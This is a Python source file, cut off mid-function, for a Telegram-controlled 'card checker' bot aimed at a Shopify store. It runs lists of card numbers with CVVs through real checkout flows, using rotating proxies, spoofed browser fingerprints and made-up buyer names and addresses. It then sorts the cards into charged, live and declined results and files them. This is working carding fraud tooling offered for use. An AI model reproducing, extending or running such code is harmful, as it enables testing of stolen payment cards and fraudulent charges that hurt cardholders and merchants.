# -*- coding: utf-8 -*-
# ╔══════════════════════════════════════════════════════╗
# ║  HORUS BOT v5 — Panel + Telegram Bot Runner          ║
# ╚══════════════════════════════════════════════════════╝
import os, sys, json, time, threading, random, re, html as _html
import uuid
from datetime import datetime
from urllib.parse import urlparse

try:
    from curl_cffi import requests as _curl_requests
    _CURL_OK = True
except ImportError:
    _curl_requests = None; _CURL_OK = False
try:
    from selenium import webdriver
    from selenium.webdriver.chrome.options import Options as ChromeOptions
    _SELENIUM_OK = True
except ImportError:
    _SELENIUM_OK = False

import requests as _plain_requests
from flask import Flask, request, jsonify, render_template_string

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
CFG_FILE = os.path.join(BASE_DIR, "config.json")
DATA_DIR = os.path.join(BASE_DIR, "data")
RES_DIR  = os.path.join(BASE_DIR, "results")
os.makedirs(DATA_DIR, exist_ok=True); os.makedirs(RES_DIR, exist_ok=True)

def _f(name): return os.path.join(DATA_DIR, name)
CARDS_FILE = _f("cards.txt")
PROXIES_FILE = _f("proxies.txt")

# ─── config ───
def load_cfg():
    if os.path.exists(CFG_FILE):
        try: return json.load(open(CFG_FILE, encoding="utf-8"))
        except Exception: pass
    return {"bot_token":"", "chat_id":"", "target":"https://obliphica.com"}

def save_cfg(c):
    json.dump(c, open(CFG_FILE, "w", encoding="utf-8"), indent=2, ensure_ascii=False)

# ─── file helpers ───
def read_lines(path):
    if not os.path.exists(path): return []
    return [l.strip() for l in open(path, encoding="utf-8") if l.strip()]

def append_line(path, line):
    with open(path, "a", encoding="utf-8") as f:
        f.write(line.strip() + "\n")

def write_lines(path, lines):
    with open(path, "w", encoding="utf-8") as f:
        for l in lines: f.write(l.strip() + "\n")

# ─── Telegram API ───
def tg(token, method, **params):
    try:
        r = _plain_requests.post(f"https://api.telegram.org/bot{token}/{method}",
                                 json=params, timeout=60)
        return r.json()
    except Exception as e:
        return {"ok": False, "description": str(e)}

def tg_send(token, chat_id, text, kb=None, parse="HTML"):
    p = {"chat_id": chat_id, "text": text, "parse_mode": parse}
    if kb: p["reply_markup"] = kb
    return tg(token, "sendMessage", **p)

def tg_edit(token, chat_id, msg_id, text, kb=None):
    p = {"chat_id": chat_id, "message_id": msg_id, "text": text, "parse_mode": "HTML"}
    if kb: p["reply_markup"] = kb
    return tg(token, "editMessageText", **p)

# ─── category icons ───
ICON = {"CHARGED":"✅","CCN_LIVE":"💳","APPROVED":"🟢","DECLINED":"❌","PENDING":"⏳",
        "CAPTCHA":"🤖","GATEWAY_UNAVAILABLE":"🚫","ERROR":"⚠️"}

# ─── Checker (core from v3.0 with debug) ───
CCN_LIVE_CODES = {"INSUFFICIENT_FUNDS","INSUFFICIENT_FUND","INVALID_CVC","INCORRECT_CVC",
    "CVV_FAIL","INVALID_CVV","CVV_ERROR","EXPIRED_CARD","INVALID_EXPIRY",
    "PAYMENTS_CREDIT_CARD_BASE_INSUFFICIENT_FUNDS","PAYMENTS_CREDIT_CARD_BASE_INVALID_CVC",
    "PAYMENTS_CREDIT_CARD_BASE_EXPIRED"}
APPROVAL_CODES = {"PAYMENTS_CREDIT_CARD_BASE_INSUFFICIENT_FUNDS","PAYMENTS_CREDIT_CARD_BASE_INVALID_CVC",
    "PAYMENTS_CREDIT_CARD_BASE_EXPIRED"}
SITE_SKIP = {"BUYER_IDENTITY_CURRENCY_NOT_SUPPORTED_BY_SHOP","PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE",
    "PAYMENTS_INVALID_GATEWAY_FOR_DEVELOPMENT_STORE","DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE",
    "DELIVERY_NO_DELIVERY_STRATEGY_AVAILABLE_FOR_MERCHANDISE_LINE","REQUIRED_ARTIFACTS_UNAVAILABLE"}

_UA_POOL = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36',
]
_CH_UA = ['"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"',
          '"Not?A_Brand";v="99", "Google Chrome";v="133", "Chromium";v="133"',
          '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"']
_CH_PLAT = ['"Windows"', '"macOS"', '"Linux"']

def _rand_ua(): return random.choice(_UA_POOL)
def _rand_ch(): return random.choice(_CH_UA)
def _rand_pl(): return random.choice(_CH_PLAT)

_SUBMIT_QUERY = (
    "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],"
    "$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){"
    "submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields "
    "postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){"
    "...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitFailed{reason __typename}"
    "...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}"
    "...on Throttled{pollAfter pollUrl queueToken __typename}"
    "...on CheckpointDenied{redirectUrl __typename}"
    "...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}"
    "fragment ReceiptDetails on Receipt{"
    "...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}"
    "...on ActionRequiredReceipt{id __typename}"
    "...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}"
)
_POLL_QUERY = (
    "query PollForReceipt($receiptId:ID!,$sessionToken:String!){"
    "receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}"
    "fragment ReceiptDetails on Receipt{"
    "...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}"
    "...on ProcessingReceipt{id pollDelay __typename}"
    "...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}"
    "...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}"
)

def find_between(s, a, b):
    try:
        i = s.find(a)
        if i == -1: return ""
        i += len(a); j = s.find(b, i)
        return s[i:j] if j != -1 else ""
    except Exception: return ""

class _Http:
    def __init__(self, proxy=None):
        self._curl = self._req = None
        self.proxy = proxy
        if _CURL_OK:
            try:
                kw = {"impersonate": "chrome136"}
                if proxy: kw["proxies"] = {"http": proxy, "https": proxy}
                self._curl = _curl_requests.Session(**kw); self._curl.verify = False
            except Exception: self._curl = None
        if self._curl is None:
            self._req = _plain_requests.Session(); self._req.verify = False
            if proxy: self._req.proxies = {"http": proxy, "https": proxy}
        self._http = self._curl or self._req
    @property
    def cookies(self): return getattr(self._http, "cookies", {})
    def get(self, url, **kw): kw.setdefault("timeout", 30); return self._http.get(url, **kw)
    def post(self, url, **kw): kw.setdefault("timeout", 30); return self._http.post(url, **kw)

class Checker:
    def __init__(self, base_url, proxy=None, verbose=False, log_cb=None):
        self.base_url = base_url.rstrip("/")
        self.proxy = proxy
        self.verbose = verbose
        self.log_cb = log_cb or (lambda m: None)
        self.http = _Http(proxy); self.session = self.http
        self.headers = {"accept":"*/*","accept-language":"en-US,en;q=0.9","priority":"u=1, i",
            "sec-ch-ua":_rand_ch(),"sec-ch-ua-mobile":"?0","sec-ch-ua-platform":_rand_pl(),
            "sec-fetch-dest":"empty","sec-fetch-mode":"cors","sec-fetch-site":"same-origin",
            "user-agent":_rand_ua()}
        self.checkout_id = self.variant_id = self.product_id = None
        self.product_title = self.product_price = self.checkout_url = None
        self._checkout_html_from_start = self.session_token = self.signature = self.stable_id = None
        self.queue_token = self.client_id = self.visit_token = self.shop_id = self.cart_token = None
        self.payment_method_identifier = self.checkpoint_data = self.delivery_line_stable_id = None
        self.requires_shipping = True
        self.graphql_base = self.build_id = self.pci_build_hash = None
        self._last_responses = []
    def _log(self, m):
        self.log_cb(m)
        if self.verbose: print(f"[*] {m}")
    def _track(self, t):
        self._last_responses.append(t)
        if len(self._last_responses) > 2: self._last_responses.pop(0)

    def addr(self):
        fn = random.choice(["James","Mary","Robert","Patricia","John","Jennifer","Michael","Linda","David","Susan"])
        ln = random.choice(["Smith","Jones","Taylor","Brown","Williams","Wilson","Johnson","Davies","Miller","Davis"])
        st = f"{random.randint(100,9999)} {random.choice(['Maple St','Oak Ave','Washington Blvd','Lakeview Dr','Park Way','Broadway','Elm St'])}"
        c, s, z = random.choice([("Ketchikan","AK","99901"),("Los Angeles","CA","90001"),("New York","NY","10001"),
            ("Houston","TX","77001"),("Miami","FL","33101"),("Chicago","IL","60601")])
        return {"firstName":fn,"lastName":ln,"address1":st,"city":c,"zoneCode":s,"postalCode":z,
                "countryCode":"US","phone":f"+1703{random.randint(210,999)}{random.randint(1000,9999)}",
                "company":"".join(random.choices("abcdefghijklmnopqrstuvwxyz", k=5))}

    def init_session(self):
        self._log("STEP 1 — /cart.js")
        try:
            r = self.session.get(f"{self.base_url}/cart.js", headers=self.headers)
            if r.status_code not in (200, 302): return False
        except Exception as e:
            self._log(f"init_session err: {e}"); return False
        ck = self.session.cookies
        self.client_id = ck.get("_shopify_y") or str(uuid.uuid4())
        self.visit_token = ck.get("_shopify_s") or str(uuid.uuid4())
        try: cd = r.json() if r.status_code == 200 else {}
        except Exception: cd = {}
        self.cart_token = cd.get("token","") or ""
        return True

    def cheapest(self):
        self._log("STEP 3 — cheapest product")
        try:
            r = self.session.get(f"{self.base_url}/products.json", headers=self.headers)
            prods = r.json().get("products", [])
            best = None; best_p = None; mp = float("inf")
            for p in prods:
                for v in p["variants"]:
                    if v.get("available"):
                        pr = float(v["price"])
                        if pr < mp: mp = pr; best = v; best_p = p; self.product_id = p["id"]
            if best:
                self.variant_id = best["id"]; self.product_price = best.get("price")
                self.product_title = best_p.get("title","") if best_p else ""
                return True
            return False
        except Exception as e:
            self._log(f"cheapest err: {e}"); return False

    def add_cart(self):
        self._log("STEP 4 — cart/add.js")
        url = f"{self.base_url}/cart/add.js"
        h = self.headers.copy()
        h["content-type"] = "application/x-www-form-urlencoded; charset=UTF-8"
        h["accept"] = "application/json, text/javascript, */*; q=0.01"
        h["x-requested-with"] = "XMLHttpRequest"
        h["origin"] = self.base_url; h["referer"] = f"{self.base_url}/cart"
        data = {"id": self.variant_id, "quantity": 1, "form_type": "product", "utf8": "✓"}
        try: r = self.session.post(url, data=data, headers=h)
        except Exception as e:
            self._log(f"cart exception: {e}"); return False
        self._log(f"cart/add status={r.status_code} body={r.text[:200]}")
        if r.status_code == 200:
            try: self.cart_token = r.json().get("cart_token", self.cart_token) or self.cart_token
            except Exception: pass
            return True
        return False

    def start_checkout(self):
        self._log("STEP 9 — start checkout")
        url = f"{self.base_url}/cart"
        h = self.headers.copy()
        h.update({"accept":"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "content-type":"application/x-www-form-urlencoded","cache-control":"max-age=0",
            "origin":self.base_url,"referer":f"{self.base_url}/cart","priority":"u=0, i",
            "sec-fetch-dest":"document","sec-fetch-mode":"navigate","sec-fetch-user":"?1",
            "upgrade-insecure-requests":"1"})
        data = f'updates%5B%5D=1&checkout=&cart_token={self.cart_token or ""}'
        r = self.session.post(url, data=data, headers=h)
        self.checkout_url = r.url; self._checkout_html_from_start = r.text
        m = re.search(r"/checkouts/(?:cn/)?([a-zA-Z0-9]+)", self.checkout_url)
        if m: self.checkout_id = m.group(1); return True
        return False

    def extract_tokens(self):
        self._log("STEP 10 — extract tokens")
        html = self._checkout_html_from_start or ""
        from_start = bool(html and "paymentMethodIdentifier" in html)
        tries = 3
        while not from_start and tries > 0:
            tries -= 1; time.sleep(2.0)
            if self.start_checkout():
                html = self._checkout_html_from_start or ""
                from_start = bool(html and "paymentMethodIdentifier" in html)
        m = re.search(r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"', html)
        if m: self.session_token = m.group(1)
        if not self.session_token:
            for p in [r'"sessionToken"\s*:\s*"(AAEB[^"]+)"', r'(AAEB[A-Za-z0-9_\-]{30,})']:
                m = re.search(p, html)
                if m: self.session_token = m.group(1); break
        for p in [r'"shopifyPaymentRequestIdentificationSignature"\s*:\s*"(eyJ[^"]+)"',
                  r'"signature"\s*:\s*"(eyJ[^"]+)"',
                  r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)']:
            m = re.search(p, html)
            if m: self.signature = m.group(1); break
        m = re.search(r'"stableId"\s*:\s*"([0-9a-f-]{36})"', html)
        self.stable_id = m.group(1) if m else str(uuid.uuid4())
        self.queue_token = find_between(html, 'queueToken&quot;:&quot;', '&quot;') or None
        self.payment_method_identifier = find_between(html, 'paymentMethodIdentifier&quot;:&quot;', '&quot;') or None
        cp = find_between(html, 'checkpointToken&quot;:&quot;', '&quot;') or find_between(html, 'captchaToken&quot;:&quot;', '&quot;')
        self.checkpoint_data = {"token": cp} if cp else None
        self.delivery_line_stable_id = find_between(html, 'deliveryLineStableId&quot;:&quot;', '&quot;') or None
        m = re.search(r'deliveryMethodTypes&quot;:\[&quot;([^&]+)&quot;', html)
        self.requires_shipping = (m.group(1) != "NONE") if m else ('requiresShipping&quot;:false' not in html)
        m = re.search(r'"buildId"\s*:\s*"([a-f0-9]{40})"', html)
        self.build_id = m.group(1) if m else "4663384ede457d59be87980de7797171b19f2a1b"
        pm = re.search(r"checkout\.pci\.shopifyinc\.com/build/([a-f0-9]+)/", html)
        self.pci_build_hash = pm.group(1) if pm else "a8e4a94"
        parsed = urlparse(self.checkout_url)
        self.graphql_base = f"{parsed.scheme}://{parsed.netloc}" if ("shopify.com" in parsed.netloc and "checkout." in parsed.netloc) else self.base_url
        return bool(self.session_token)

    def vault(self, cc):
        parts = cc.strip().split("|")
        if len(parts) != 4: return None
        num, mo, yr, cvv = parts
        a = self.addr()
        url = "https://checkout.pci.shopifyinc.com/sessions"
        h = {"accept":"application/json","accept-language":"en-US,en;q=0.9","content-type":"application/json",
             "origin":"https://checkout.pci.shopifyinc.com","referer":f"https://checkout.pci.shopifyinc.com/build/{self.pci_build_hash}/number-ltr.html",
             "sec-ch-ua":self.headers.get("sec-ch-ua",""),"sec-ch-ua-mobile":"?0",
             "sec-ch-ua-platform":self.headers.get("sec-ch-ua-platform",""),
             "sec-fetch-dest":"empty","sec-fetch-mode":"cors","sec-fetch-site":"same-origin",
             "user-agent":self.headers.get("user-agent",""),"priority":"u=1, i"}
        if self.signature: h["shopify-identification-signature"] = self.signature
        p = {"credit_card":{"number":num.strip(),"month":int(mo.strip()),"year":int(yr.strip()),
            "verification_value":cvv.strip(),"start_month":None,"start_year":None,"issue_number":"",
            "name":f"{a['firstName']} {a['lastName']}"},
            "payment_session_scope":urlparse(self.base_url).netloc}
        try: r = self.session.post(url, json=p, headers=h)
        except Exception as e:
            self._log(f"vault err: {e}"); return None
        if r.status_code in (200, 201):
            try: return r.json().get("id")
            except Exception: return None
        self._log(f"vault HTTP {r.status_code}: {r.text[:200]}"); return None

    def delivery(self, a, dest_changed=False):
        sid = self.stable_id
        line = {"selectedDeliveryStrategy":{"deliveryStrategyMatchingConditions":
                {"estimatedTimeInTransit":{"any":True},"shipments":{"any":True}},"options":{}},
                "targetMerchandiseLines":{"lines":[{"stableId":sid}]},
                "deliveryMethodTypes":["SHIPPING"],"expectedTotalPrice":{"any":True},
                "destinationChanged":dest_changed,
                "destination":{"streetAddress":{"address1":a["address1"],"address2":"",
                    "city":a["city"],"countryCode":a["countryCode"],"postalCode":a["postalCode"],
                    "company":a.get("company",""),"firstName":a["firstName"],"lastName":a["lastName"],
                    "zoneCode":a["zoneCode"],"phone":a["phone"]}}}
        if not self.requires_shipping:
            line["deliveryMethodTypes"] = ["NONE"]; line["destinationChanged"] = False
            line.pop("destination", None)
        if self.delivery_line_stable_id: line["stableId"] = self.delivery_line_stable_id
        return {"deliveryLines":[line],"noDeliveryRequired":[],"useProgressiveRates":False,
                "prefetchShippingRatesStrategy":None}

    def gql_headers(self):
        h = self.headers.copy()
        h.update({"accept":"application/json","accept-language":"en-US,en;q=0.9","content-type":"application/json",
            "origin":self.base_url,"priority":"u=1, i","referer":self.checkout_url or self.base_url,
            "shopify-checkout-client":"checkout-web/1.0",
            "shopify-checkout-source":f'id="{self.checkout_id}", type="cn"',
            "x-checkout-one-session-token":self.session_token or "",
            "x-checkout-web-deploy-stage":"production",
            "x-checkout-web-server-handling":"fast","x-checkout-web-server-rendering":"yes",
            "x-checkout-web-source-id":self.checkout_id or "",
            "x-checkout-web-build-id":self.build_id or "4663384ede457d59be87980de7797171b19f2a1b"})
        return h

    def submit_payload(self, sid, a):
        email = f"{a['firstName'].lower()}{random.randint(10,99)}@gmail.com"
        return {"query":_SUBMIT_QUERY,"operationName":"SubmitForCompletion",
            "variables":{"attemptToken":f"{self.checkout_id}-{random.random()}","metafields":[],
            "analytics":{"requestUrl":f"{self.base_url}/checkouts/cn/{self.checkout_id}","pageId":str(uuid.uuid4()).upper()},
            "input":{"checkpointData":self.checkpoint_data,"sessionInput":{"sessionToken":self.session_token},
                "queueToken":self.queue_token,"discounts":{"lines":[],"acceptUnexpectedDiscounts":True},
                "delivery":self.delivery(a, False),
                "merchandise":{"merchandiseLines":[{"stableId":self.stable_id,"quantity":{"items":{"value":1}},
                    "expectedTotalPrice":{"any":True},
                    "merchandise":{"productVariantReference":{
                        "id":f"gid://shopify/ProductVariantMerchandise/{self.variant_id}",
                        "variantId":f"gid://shopify/ProductVariant/{self.variant_id}",
                        "properties":[],"sellingPlanId":None,"sellingPlanDigest":None}},
                    "lineComponentsSource":None,"lineComponents":[]}]},
                "payment":{"totalAmount":{"any":True},"paymentLines":[{
                    "paymentMethod":{"directPaymentMethod":{
                        "paymentMethodIdentifier":self.payment_method_identifier,"sessionId":sid,
                        "billingAddress":{"streetAddress":{"address1":a["address1"],"address2":"",
                            "city":a["city"],"countryCode":a["countryCode"],"postalCode":a["postalCode"],
                            "company":a.get("company",""),"firstName":a["firstName"],"lastName":a["lastName"],
                            "zoneCode":a["zoneCode"],"phone":a["phone"]}}}},
                    "amount":{"any":True},"dueAt":None}],
                    "billingAddress":{"streetAddress":{"address1":a["address1"],"address2":"",
                        "city":a["city"],"countryCode":a["countryCode"],"postalCode":a["postalCode"],
                        "company":a.get("company",""),"firstName":a["firstName"],"lastName":a["lastName"],
                        "zoneCode":a["zoneCode"],"phone":a["phone"]}}},
                "buyerIdentity":{"buyerIdentity":{"presentmentCurrency":"USD","countryCode":"US"},
                    "contactInfoV2":{"emailOrSms":{"value":email,"emailOrSmsChanged":False}},
                    "marketingConsent":[{"email":{"value":email}}],"shopPayOptInPhone":{"countryCode":"US"}},
                "tip":{"tipLines":[]},"taxes":{"proposedAllocations":None,"proposedTotalAmount":{"any":True},
                    "proposedTotalIncludedAmount":None,"proposedMixedStateTotalAmount":None,"proposedExemptions":[]},
                "note":{"message":None,"customAttributes":[]},"localizationExtension":{"fields":[]},
                "nonNegotiableTerms":None,
                "scriptFingerprint":{"signature":None,"signatureUuid":None,"lineItemScriptChanges":[],
                    "paymentScriptChanges":[],"shippingScriptChanges":[]},
                "optionalDuties":{"buyerRefusesDuties":False}}}}

    def poll(self, rid, tries=12, delay=0.6):
        if not rid: return ("ERROR", rid, {"msg":"no receipt"})
        url = f"{self.graphql_base}/checkouts/unstable/graphql"; h = self.gql_headers()
        last = None
        for i in range(tries):
            try: r = self.session.post(url, json={"query":_POLL_QUERY,"operationName":"PollForReceipt",
                    "variables":{"receiptId":rid,"sessionToken":self.session_token}}, headers=h)
            except Exception: time.sleep(delay); continue
            if r.status_code != 200: time.sleep(delay); continue
            try: res = r.json()
            except Exception: time.sleep(delay); continue
            rec = (res.get("data") or {}).get("receipt") or {}
            tn = rec.get("__typename",""); last = tn
            if tn == "ProcessedReceipt" or rec.get("orderIdentity"): return ("CHARGED", rid, rec)
            if tn == "FailedReceipt":
                e = rec.get("processingError") or {}; code = e.get("code","UNKNOWN"); msg = e.get("messageUntranslated","")
                if "CAPTCHA" in code.upper(): return ("CAPTCHA", rid, {"code":code,"msg":msg})
                return ("DECLINED", rid, {"code":code,"msg":msg})
            if tn == "ActionRequiredReceipt": return ("ACTION_REQUIRED", rid, rec)
            time.sleep(delay)
        return ("PENDING", rid, {"msg":f"timeout last={last}"})

    def submit(self, sid, a):
        if not (self.session_token and sid): return None
        if not self.payment_method_identifier: return {"__reject__":"NO_PAYMENT_METHOD_IDENTIFIER"}
        url = f"{self.graphql_base}/checkouts/unstable/graphql"; h = self.gql_headers()
        p = self.submit_payload(sid, a)
        for n in range(12):
            try: r = self.session.post(url, json=p, headers=h)
            except Exception: return None
            self._track(r.text[:300])
            try: res = r.json()
            except Exception: return None
            if "errors" in res and res.get("data") is None: return None
            sub = (res.get("data") or {}).get("submitForCompletion", {})
            tn = sub.get("__typename","")
            if tn in ("SubmitSuccess","SubmitAlreadyAccepted","SubmittedForCompletion"):
                return (sub.get("receipt") or {}).get("id")
            if tn == "Throttled":
                self.queue_token = sub.get("queueToken", self.queue_token)
                time.sleep(max(1.0, (sub.get("pollAfter",1000) or 1000)/1000.0))
                p["variables"]["input"]["queueToken"] = self.queue_token; continue
            if tn == "CheckpointDenied": return {"__reject__":"CAPTCHA_REQUIRED"}
            if tn == "SubmitRejected":
                codes = [e.get("code","") for e in sub.get("errors",[])]
                if any(c in codes for c in ("WAITING_PENDING_TERMS","TAX_NEW_TAX_MUST_BE_ACCEPTED","PENDINGTERMVIOLATION")):
                    return {"__reject__":"WAITING_PENDING_TERMS"}
                if "PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE" in codes: return {"__reject__":"PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE"}
                if any(c in SITE_SKIP for c in codes): return {"__reject__":codes[0]}
                return {"__reject__":codes[0] if codes else "SUBMIT_REJECTED"}
            if tn == "SubmitFailed": return None
            time.sleep(0.5)
        return None

    def run(self, cc):
        if not self.init_session(): return ("ERROR","session_init_failed")
        if not self.cheapest(): return ("ERROR","no_product")
        if not self.add_cart(): return ("ERROR","cart_add_failed")
        if not self.start_checkout(): return ("ERROR","checkout_start_failed")
        if not self.extract_tokens(): return ("ERROR","no_session_token")
        if not self.payment_method_identifier: return ("GATEWAY_UNAVAILABLE","NO_PAYMENT_METHOD_IDENTIFIER")
        sid = self.vault(cc)
        if not sid: return ("ERROR","vault_failed")
        a = self.addr()
        res = self.submit(sid, a)
        if isinstance(res, dict) and "__reject__" in res:
            code = res["__reject__"]
            if code in CCN_LIVE_CODES: return ("CCN_LIVE", code)
            if code in APPROVAL_CODES: return ("APPROVED", code)
            if code == "CAPTCHA_REQUIRED": return ("CAPTCHA", code)
            if code in ("WAITING_PENDING_TERMS","PAYMENTS_PROPOSED_GATEWAY_UNAVAILABLE"): return ("GATEWAY_UNAVAILABLE", code)
            return ("DECLINED", code)
        if not res: return ("ERROR","no_receipt")
        st, rid, d = self.poll(res)
        if st == "CHARGED":
            oi = (d or {}).get("orderIdentity") or {}
            return ("CHARGED", f"{rid} order={oi.get('id','')}")
        if st == "DECLINED":
            code = (d or {}).get("code","UNKNOWN"); msg = (d or {}).get("msg","")
            if code in CCN_LIVE_CODES: return ("CCN_LIVE", f"{code} | {msg}")
            return ("DECLINED", f"{code} | {msg}")
        if st == "CAPTCHA": return ("CAPTCHA", (d or {}).get("code",""))
        if st == "PENDING": return ("PENDING", str(d))
        if st == "ACTION_REQUIRED": return ("PENDING","3ds_required")
        return ("ERROR", str(d))

# ─── job runner (bot-scoped) ───
JOB = {"running": False, "total": 0, "done": 0, "current": "", "log": [], "chat_id": None,
       "msg_id": None, "token": "", "counts": {}}
JOB_LOCK = threading.Lock()

def _job_notify(text, edit=True):
    tok, cid, mid = JOB["token"], JOB["chat_id"], JOB["msg_id"]
    if not tok or not cid: return
    if edit and mid:
        tg_edit(tok, cid, mid, text)
    else:
        tg_send(tok, cid, text)

def run_job(cards, proxies, target, token, chat_id, msg_id):
    with JOB_LOCK:
        JOB.update({"running":True,"total":len(cards),"done":0,"current":"",
                    "log":[],"chat_id":chat_id,"msg_id":msg_id,"token":token,"counts":{}})
    try:
        for i, cc in enumerate(cards, 1):
            JOB["current"] = cc
            proxy = random.choice(proxies) if proxies else None
            c = Checker(target, proxy=proxy, verbose=False)
            try: cat, detail = c.run(cc)
            except Exception as e: cat, detail = "ERROR", str(e)[:150]
            JOB["counts"][cat] = JOB["counts"].get(cat,0)+1
            JOB["done"] = i
            JOB["log"].append(f"[{i}/{len(cards)}] {ICON.get(cat,'•')} {cat} | {detail}")
            line = f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] {cc} | {detail}"
            with open(os.path.join(RES_DIR, f"{cat}.txt"), "a", encoding="utf-8") as f: f.write(line+"\n")
            # push live update
            summary = "\n".join(JOB["log"][-12:])
            total_line = f"<b>📊 {i}/{len(cards)}</b>\n<pre>{_html.escape(summary)}</pre>"
            _job_notify(total_line)
            time.sleep(random.uniform(0.8, 2.0))
    finally:
        JOB["running"] = False
        s = "\n".join(f"{ICON.get(k,'•')} {k}: <b>{v}</b>" for k,v in sorted(JOB["counts"].items(), key=lambda x:-x[1]))
        _job_notify(f"<b>✅ انتهى الفحص</b>\n\n{s}\n\nالبطاقات المتبقية: <b>{JOB['total']}</b>")
        JOB["chat_id"] = JOB["msg_id"] = JOB["token"] = None

# ─── Telegram Bot Long Polling ───
BOT_STOP = threading.Event()
BOT_THREAD = None

def main_menu_kb():
    return {"inline_keyboard":[
        [{"text":"🔍 فحص بطاقة واحدة","callback_data":"one"}],
        [{"text":"📄 فحص ملف بطاقات","callback_data":"file"}],
        [{"text":"📋 البطاقات المحفوظة","callback_data":"cards"}],
        [{"text":"🌐 البروكسيات","callback_data":"prox"}],
        [{"text":"⚙️ الهدف","callback_data":"target"}],
        [{"text":"📊 الإحصائيات","callback_data":"stats"}],
    ]}

def get_kb():
    return {"inline_keyboard":[
        [{"text":"🔍 فحص بطاقة","callback_data":"one"},
         {"text":"📄 فحص ملف","callback_data":"file"}],
        [{"text":"📋 البطاقات","callback_data":"cards"},
         {"text":"🌐 البروكسي","callback_data":"prox"}],
        [{"text":"⚙️ الهدف","callback_data":"target"},
         {"text":"📊 إحصائيات","callback_data":"stats"}],
    ]}

def handle_update(upd, token, cfg):
    cid = cfg.get("chat_id")
    if not cid: return
    if "callback_query" in upd:
        q = upd["callback_query"]; data = q.get("data",""); mid = q["message"]["message_id"]
        chat = str(q["message"]["chat"]["id"])
        if data == "one":
            tg_send(token, chat, "🔍 <b>أرسل البطاقة الآن</b>\n<code>number|month|year|cvv</code>")
        elif data == "file":
            tg_send(token, chat, "📄 <b>أرسل ملف .txt</b>\nكل سطر بطاقة: <code>number|month|year|cvv</code>")
        elif data == "cards":
            lines = read_lines(CARDS_FILE)
            if not lines:
                tg_send(token, chat, "📋 ما فيه بطاقات محفوظة.")
            else:
                txt = f"📋 <b>البطاقات ({len(lines)})</b>\n<pre>{_html.escape(chr(10).join(lines[:30]))}</pre>"
                tg_send(token, chat, txt, get_kb())
        elif data == "prox":
            lines = read_lines(PROXIES_FILE)
            if not lines:
                tg_send(token, chat, "🌐 ما فيه بروكسيات.\nأرسل رسالة بهذا الشكل:\n<code>user:pass@host:port</code>\nأو ملف .txt")
            else:
                txt = f"🌐 <b>البروكسيات ({len(lines)})</b>\n<pre>{_html.escape(chr(10).join(lines[:30]))}</pre>"
                tg_send(token, chat, txt, get_kb())
        elif data == "target":
            tg_send(token, chat, f"⚙️ <b>الهدف الحالي</b>\n<code>{_html.escape(cfg.get('target',''))}</code>\n\nأرسل رابط جديد لتبديله.")
        elif data == "stats":
            files = os.listdir(RES_DIR)
            st = "\n".join(f"{ICON.get(f[:-4],'•')} {f[:-4]}: <b>{len(read_lines(os.path.join(RES_DIR,f)))}</b>" for f in sorted(files))
            tg_send(token, chat, f"<b>📊 الإحصائيات</b>\n\n{st or 'لا يوجد'}", get_kb())
        return

    if "message" not in upd: return
    m = upd["message"]; chat = str(m["chat"]["id"]); text = (m.get("text") or "").strip()
    if chat != str(cid): return

    # command
    if text == "/start" or text == "/menu":
        tg_send(token, chat, "🛡️ <b>HORUS Bot</b>\nاختر العملية:", get_kb()); return
    if text == "/help":
        tg_send(token, chat, "أرسل بطاقة: <code>4111...|12|2029|123</code>\nأو ملف .txt بالبطاقات\nأو بروكسي: <code>user:pass@host:port</code>", get_kb()); return
    if text == "/cards":
        lines = read_lines(CARDS_FILE)
        tg_send(token, chat, f"📋 {len(lines)} بطاقة محفوظة.", get_kb()); return
    if text == "/clear_cards":
        write_lines(CARDS_FILE, []); tg_send(token, chat, "🧹 تم حذف البطاقات.", get_kb()); return
    if text == "/clear_prox":
        write_lines(PROXIES_FILE, []); tg_send(token, chat, "🧹 تم حذف البروكسيات.", get_kb()); return

    # file upload
    if "document" in m:
        try:
            fobj = m["document"]; fid = fobj["file_id"]
            r = tg(token, "getFile", file_id=fid)
            if r.get("ok"):
                fp = r["result"]["file_path"]
                raw = _plain_requests.get(f"https://api.telegram.org/file/bot{token}/{fp}", timeout=30).text
                lines = [l.strip() for l in raw.splitlines() if l.strip()]
